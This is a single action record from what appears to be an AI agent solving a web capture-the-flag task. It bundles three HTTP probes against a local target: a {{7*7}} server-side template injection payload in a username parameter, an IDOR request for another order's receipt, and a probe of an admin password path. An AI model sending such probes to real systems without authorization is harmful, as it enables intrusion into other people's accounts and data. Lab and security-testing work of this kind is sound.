# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 并行测试dashboard SSTI、orderId IDOR、/password/admin探测

## Params

```json
{"@action":"tool_compose","human_readable_thought":"并行测试dashboard SSTI、orderId IDOR、/password/admin探测","identifier":"idor_ssti_parallel_probe","next_movements":[{"content":"对user_id/orderId/username全参数系统性fuzz：SSTI、IDOR遍历、路径探测","id":"idor_ssti_full_fuzz","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"dashboard_ssti\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /dashboard?username={{7*7}} 测试dashboard用户名参数SSTI反射，携带session cookie\",\"depends_on\":[],\"params\":{\"url\":\"http://127.0.0.1:32771/dashboard\",\"query-params\":\"username={{7*7}}\",\"method\":\"GET\",\"headers\":\"Cookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.apLxnw.vDyLuNI9ux--r6yfBGzvWY7bO9o\",\"redirect-times\":0,\"timeout\":10,\"show-request\":\"no\"}},{\"call_id\":\"order_idor_1\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /order/1/receipt 测试orderId=1的IDOR，观察是否返回其他用户订单数据或flag\",\"depends_on\":[],\"params\":{\"url\":\"http://127.0.0.1:32771/order/1/receipt\",\"method\":\"GET\",\"headers\":\"Cookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.apLxnw.vDyLuNI9ux--r6yfBGzvWY7bO9o\",\"redirect-times\":0,\"timeout\":10,\"show-request\":\"no\"}},{\"call_id\":\"password_admin\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /password/admin 探测admin用户是否存在\",\"depends_on\":[],\"params\":{\"url\":\"http://127.0.0.1:32771/password/admin\",\"method\":\"GET\",\"redirect-times\":0,\"timeout\":10,\"show-request\":\"no\"}}]"}
```

